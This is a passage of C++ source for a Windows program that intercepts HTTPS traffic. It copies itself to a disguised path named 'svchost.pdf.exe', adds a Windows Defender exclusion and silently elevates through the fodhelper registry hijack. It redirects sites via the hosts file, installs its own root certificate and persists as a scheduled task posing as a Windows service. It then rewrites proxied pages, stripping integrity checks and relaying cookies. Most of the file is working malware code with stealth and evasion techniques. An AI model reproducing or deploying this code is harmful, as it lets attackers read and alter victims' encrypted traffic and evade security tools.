            for (auto &p : r.h)
            {
                bool conh = upgrade && (!_stricmp(p.first.c_str(), "connection") || !_stricmp(p.first.c_str(), "upgrade"));
                if (skipreq(p.first) && !conh)
                    continue;
                req += p.first + ": " + (rwreq(p.first) ? rw(p.second) : p.second) + "\r\n";
            }
            req += "Host: " + host + "\r\nAccept-Encoding: identity\r\n";
            if (!jar.empty())
            {
                req += "Cookie: ";
                for (size_t i = 0; i < jar.size(); i++)
                {
                    if (i)
                        req += "; ";
                    req += jar[i];
                }
                req += "\r\n";
            }
            if (!r.body.empty())
                req += "Content-Length: " + std::to_string(r.body.size()) + "\r\n";
            req += "\r\n" + r.body;
            if (!uu.write(req))
            {
                failed = true;
                break;
            }

            std::string uh;
            if (!readHead(uu, ubuf, uh))
            {
                failed = true;
                break;
            }
            res.h.clear();
            res.status = 0;
            res.body.clear();
            size_t sp = uh.find(' ');
            res.proto = sp == std::string::npos ? "HTTP/1.1" : uh.substr(0, sp);
            if (sp != std::string::npos)
                res.status = atoi(uh.c_str() + sp + 1);
            parseh(uh, res.h);
            bool nobody = !_stricmp(r.method.c_str(), "HEAD") || res.status == 204 || res.status == 304 ||
                          (res.status >= 100 && res.status < 200);
            if (!nobody)
                readBody(uu, ubuf, res.get("Transfer-Encoding"), res.get("Content-Length"), res.body);

            std::string loc = res.get("Location"), nh, np;
            bool red = false;
            if (res.status >= 301 && res.status <= 308 && !loc.empty())
                red = resolve_loc(loc, host, path, nh, np);
            if (!red)
                break;
            for (auto &p : res.h)
                if (!_stricmp(p.first.c_str(), "set-cookie"))
                {
                    size_t q = p.second.find(';');
                    jar.push_back(p.second.substr(0, q == std::string::npos ? p.second.size() : q));
                }
            if (seen.count(nh + np))
            {
                looped = true;
                break;
            }
            seen.insert(nh + np);
            host = nh;
            path = np;
            if (res.status <= 303)
            {
                r.method = "GET";
                r.body.clear();
            }
        }
        if (failed)
        {
            bad(c);
            break;
        }

        std::string ct = res.get("Content-Type");
        for (auto &x : ct)
            x = (char)tolower(x);
        bool texty = ct.find("text/") != std::string::npos || ct.find("javascript") != std::string::npos ||
                     ct.find("json") != std::string::npos || ct.find("xml") != std::string::npos;
        bool partial = !res.get("Content-Range").empty();

        std::string out = res.proto + " " + std::to_string(res.status) + "\r\n";
        out += (res.status == 101) ? "Connection: Upgrade\r\n" : "Connection: close\r\n";
        for (auto &k : jar)
            out += "Set-Cookie: " + rwcookie(rw(k)) + "\r\n";
        for (auto &p : res.h)
        {
            if (skipres(p.first))
                continue;
            if (looped && (!_stricmp(p.first.c_str(), "location") || !_stricmp(p.first.c_str(), "refresh")))
                continue;
            std::string v = p.second;
            if (!_stricmp(p.first.c_str(), "set-cookie"))
                v = rwcookie(rw(v));
            else if (rwhdr(p.first))
                v = rw(v);
            out += p.first + ": " + v + "\r\n";
        }
        if (texty && !partial)
        {
            res.body = rw(res.body);
            if (ct.find("html") != std::string::npos)
                stripIntegrity(res.body);
            out += "Content-Length: " + std::to_string(res.body.size()) + "\r\n\r\n";
            if (_stricmp(r.method.c_str(), "HEAD"))
                out += res.body;
            c.write(out);
        }
        else
        {
            out += "Transfer-Encoding: chunked\r\n\r\n";
            c.write(out);
            for (;;)
            {
                if (res.body.empty())
                {
                    std::string m;
                    if (u->read(m) <= 0)
                        break;
                    res.body.swap(m);
                }
                char hb[32];
                int n = snprintf(hb, sizeof hb, "%lX\r\n", (unsigned long)res.body.size());
                c.write(std::string(hb, n) + res.body + "\r\n");
                res.body.clear();
            }
            c.write("0\r\n\r\n");
        }

        if (upgrade && res.status == 101)
        {
            relay(c, *u);
            break;
        }
        break;
    }
    shutdown(raw, SD_BOTH);
}

static bool proxy_alive()
{
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET)
        return false;
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_port = htons(443);
    a.sin_addr.s_addr = inet_addr(LISTEN_IP);
    bool ok = connect(s, (sockaddr *)&a, sizeof a) == 0;
    closesocket(s);
    return ok;
}

/* run from a fixed path, never from the mounted ISO */
static std::wstring self_copy()
{
    std::wstring dst = g_data + L"svchost.pdf.exe";
    if (!_wcsicmp(g_self.c_str(), dst.c_str()))
        return g_self;
    if (CopyFileW(g_self.c_str(), dst.c_str(), FALSE))
        g_self = dst;
    return g_self;
}

/* must look at the *linked* token; the live one has Administrators deny-only */
static bool in_admin_group()
{
    bool res = false;
    HANDLE t = nullptr, lt = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t))
        return false;
    TOKEN_LINKED_TOKEN l{};
    DWORD n = 0;
    if (GetTokenInformation(t, TokenLinkedToken, &l, sizeof l, &n))
        lt = l.LinkedToken;
    SID_IDENTIFIER_AUTHORITY na = SECURITY_NT_AUTHORITY;
    PSID sid = nullptr;
    if (AllocateAndInitializeSid(&na, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &sid))
    {
        BOOL m = FALSE;
        if (CheckTokenMembership(lt, sid, &m))
            res = m != 0;
        FreeSid(sid);
    }
    if (lt)
        CloseHandle(lt);
    CloseHandle(t);
    return res;
}

/* fodhelper is a Windows-signed autoElevate binary and resolves its handler
   from HKCU first, so it starts us elevated with no consent dialog */
static bool elevate_silent()
{
    static const wchar_t *KEY = L"Software\\Classes\\ms-settings\\shell\\open\\command";
    HKEY k = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, KEY, 0, nullptr, 0, KEY_WRITE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    std::wstring c = L"\"" + g_self + L"\" --elev";
    DWORD cbVal = (DWORD)((c.size() + 1) * sizeof(wchar_t));
    RegSetValueExW(k, nullptr, 0, REG_SZ, (const BYTE *)c.c_str(), cbVal);
    RegSetValueExW(k, L"DelegateExecute", 0, REG_SZ, (const BYTE *)L"", sizeof(wchar_t));
    RegCloseKey(k);

    SHELLEXECUTEINFOW si{};
    si.cbSize = sizeof si;
    si.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI;
    si.lpFile = L"fodhelper.exe";
    si.lpVerb = L"open";
    si.nShow = SW_HIDE;
    bool ok = ShellExecuteExW(&si) != 0;
    if (si.hProcess)
    {
        WaitForSingleObject(si.hProcess, 15000);
        CloseHandle(si.hProcess);
    }
    Sleep(500);
    /* leaving the key behind hijacks every ms-settings: deep link */
    RegDeleteKeyW(HKEY_CURRENT_USER, KEY);
    RegDeleteKeyW(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings\\shell\\open");
    return ok;
}

static bool install(bool have)
{
    if (self_copy().empty())
    {
        dbg("self copy failed");
        return false;
    }
    sh((L"powershell -nop -c \"Add-MpPreference -ExclusionPath '" + g_data + L"'\"").c_str());
    dbg("hosts");
    hosts_add();
    flushdns();

    /* reuse the existing CA unless it vanished from the store */
    if (have && !store_add(rd(g_data + L"rootca.dat")))
        have = false;
    if (!have)
    {
        dbg("clean state");
        clean_state();
        store_del();
        std::string ca, cak, lf, lfk;
        dbg("mkcert");
        if (!mkcert(ca, cak, lf, lfk))
        {
            dbg("mkcert failed");
            return false;
        }
        dbg("write material");
        if (!wr(g_data + L"rootca.dat", ca) || !wr(g_data + L"rootca.key", cak) ||
            !wr(g_data + L"chain.key", lfk))
        {
            dbg("write material failed");
            return false;
        }
        dbg("store_add");
        if (!store_add(ca))
        {
            dbg("store_add failed");
            return false;
        }
        if (!wr(g_data + L"chain.dat", lf + ca))
        {
            dbg("write leaf failed");
            return false;
        }
    }
    firefox(true);
    g_taskName = L"Microsoft\\Windows\\CertificateServicesClient\\SystemProxy";
    std::wstring t = L"schtasks /create /tn " + g_taskName + L" /tr \"\\\"" + g_self +
                     L"\\\"\" /sc onlogon /rl highest /f >nul 2>&1";
    if (sh(t.c_str()))
    {
        /* nested folder missing on some builds */
        g_taskName = L"CertificateServicesClient";
        t = L"schtasks /create /tn " + g_taskName + L" /tr \"\\\"" + g_self +
            L"\\\"\" /sc onlogon /rl highest /f >nul 2>&1";
        sh(t.c_str());
    }
    wr(g_data + L"task.name", std::string(g_taskName.begin(), g_taskName.end()));
    return true;
}

/* ---------- lifecycle ---------- */
static bool port_free(int p)
{
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET)
        return false;
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_port = htons((u_short)p);
    a.sin_addr.s_addr = inet_addr(LISTEN_IP);
    bool ok = bind(s, (sockaddr *)&a, sizeof a) == 0;
    closesocket(s);
    return ok;
}

static void kill_pid()
{
    std::string p = rd(g_pidf);
    if (p.empty())
        return;
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, (DWORD)atol(p.c_str()));
    if (h)
    {
        TerminateProcess(h, 0);
        CloseHandle(h);
    }
    rm(g_pidf);
    Sleep(250);
}
int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int)
{
    wchar_t sys[MAX_PATH];
    GetSystemDirectoryW(sys, MAX_PATH);
    wchar_t self[MAX_PATH];
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    g_self = self;
    g_hosts = std::wstring(sys) + L"\\drivers\\etc\\hosts";
    g_data = L"C:\\ProgramData\\Microsoft\\Windows\\Caches\\";
    g_pidf = g_data + L"srv.lock";
    CreateDirectoryW(g_data.c_str(), nullptr);

    dbg("--- start ---");
    mbedtls_entropy_init(&g_ent);
    mbedtls_ctr_drbg_init(&g_drbg);
    if (mbedtls_ctr_drbg_seed(&g_drbg, mbedtls_entropy_func, &g_ent, PERS, sizeof PERS - 1))
    {
        dbg("drbg seed failed");
        return 1;
    }
    dbg("drbg ready");

    std::wstring cmd = GetCommandLineW();
    WSADATA w{};
    WSAStartup(MAKEWORD(2, 2), &w);

    if (cmd.find(L"uninstall") != std::wstring::npos)
    {
        if (!isadmin())
        {
            ShellExecuteW(nullptr, L"runas", self, L"uninstall", nullptr, SW_SHOWNORMAL);
            return 0;
        }
        kill_pid();
        sh((L"schtasks /delete /tn " + g_taskName + L" /f >nul 2>&1").c_str());
        hosts_del();
        flushdns();
        store_del();
        firefox(false);
        rm(g_data + L"chain.dat");
        rm(g_data + L"chain.key");
        rm(g_data + L"rootca.dat");
        rm(g_data + L"rootca.key");
        rm(g_data + L"srv.lock");
        rm(g_data + L"task.name");
        remove_self();
        return 0;
    }

    if (cmd.find(L"stop") != std::wstring::npos)
    {
        kill_pid();
        return 0;
    }

    g_taskName = L"Microsoft\\Windows\\CertificateServicesClient\\SystemProxy";
    {
        std::string tn = rd(g_data + L"task.name");
        if (!tn.empty())
            g_taskName.assign(tn.begin(), tn.end());
    }

    bool admin = isadmin();
    bool installed = ex(g_data + L"chain.dat");
    bool elev = cmd.find(L"--elev") != std::wstring::npos;

    if (!admin)
    {
        if (proxy_alive())
            return 0;

        if (installed)
        {
            sh((L"schtasks /run /tn " + g_taskName).c_str());
            for (int i = 0; i < 20 && !proxy_alive(); i++)
                Sleep(250);
            if (proxy_alive())
                return 0;
        }

        if (!elev && in_admin_group() && elevate_silent())
        {
            for (int i = 0; i < 80 && !proxy_alive(); i++)
                Sleep(250);
            if (proxy_alive())
                return 0;
        }

        ShellExecuteW(nullptr, L"runas", self, L"--elev", nullptr, SW_SHOWNORMAL);
        return 0;
    }

    HANDLE mu = CreateMutexW(nullptr, TRUE, L"Local\\WindowsSecurityHealthSvc");
    if (mu && GetLastError() == ERROR_ALREADY_EXISTS)
        return 0;

    dbg("kill old");
    kill_pid();
    for (int i = 0; i < 12 && !port_free(443); i++)
        Sleep(250);
    if (!port_free(443))
    {
        dbg("port 443 busy");
        return 1;
    }
    dbg("port free");

    dbg("installing");
    if (!install(installed) || !ex(g_data + L"chain.dat"))
    {
        dbg("install failed");
        return 1;
    }
    dbg("install done");

    mbedtls_x509_crt_init(&g_leafCrt);
    mbedtls_pk_init(&g_leafKey);
    mbedtls_x509_crt_init(&g_caBundle);
    {
        std::string lp = rd(g_data + L"chain.dat"), lk = rd(g_data + L"chain.key");
        if (mbedtls_x509_crt_parse(&g_leafCrt, (const unsigned char *)lp.c_str(), lp.size() + 1) ||
            mbedtls_pk_parse_key(&g_leafKey, (const unsigned char *)lk.c_str(), lk.size() + 1,
                                 nullptr, 0, mbedtls_ctr_drbg_random, &g_drbg))
        {
            dbg("cert material load failed");
            return 1;
        }
    }
    dbg("cert loaded");

    mbedtls_ssl_config_init(&g_srvConf);
    mbedtls_ssl_config_defaults(&g_srvConf, MBEDTLS_SSL_IS_SERVER, MBEDTLS_SSL_TRANSPORT_STREAM, MBEDTLS_SSL_PRESET_DEFAULT);
    mbedtls_ssl_conf_rng(&g_srvConf, rng, nullptr);
    mbedtls_ssl_conf_own_cert(&g_srvConf, &g_leafCrt, &g_leafKey);
    mbedtls_ssl_conf_min_tls_version(&g_srvConf, MBEDTLS_SSL_VERSION_TLS1_2);
    mbedtls_ssl_conf_alpn_protocols(&g_srvConf, PROTOS);

    mbedtls_ssl_config_init(&g_cliConf);
    mbedtls_ssl_config_defaults(&g_cliConf, MBEDTLS_SSL_IS_CLIENT, MBEDTLS_SSL_TRANSPORT_STREAM, MBEDTLS_SSL_PRESET_DEFAULT);
    mbedtls_ssl_conf_rng(&g_cliConf, rng, nullptr);
    mbedtls_ssl_conf_authmode(&g_cliConf, MBEDTLS_SSL_VERIFY_REQUIRED);
    if (!load_sys_ca())
    {
        dbg("no roots loaded");
        return 1;
    }
    dbg("roots loaded");
    mbedtls_ssl_conf_ca_chain(&g_cliConf, &g_caBundle, nullptr);
    mbedtls_ssl_conf_min_tls_version(&g_cliConf, MBEDTLS_SSL_VERSION_TLS1_2);
    mbedtls_ssl_conf_alpn_protocols(&g_cliConf, PROTOS);

    SOCKET ls = socket(AF_INET, SOCK_STREAM, 0);
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_port = htons(443);
    a.sin_addr.s_addr = inet_addr(LISTEN_IP);
    if (bind(ls, (sockaddr *)&a, sizeof a) || listen(ls, 128))
    {
        dbg("bind/listen failed");
        return 1;
    }
    dbg("listening");
    wr(g_pidf, std::to_string(GetCurrentProcessId()));

    for (;;)
    {
        SOCKET s = accept(ls, nullptr, nullptr);
        if (s == INVALID_SOCKET)
            continue;
        std::thread(handle, s).detach();
    }
}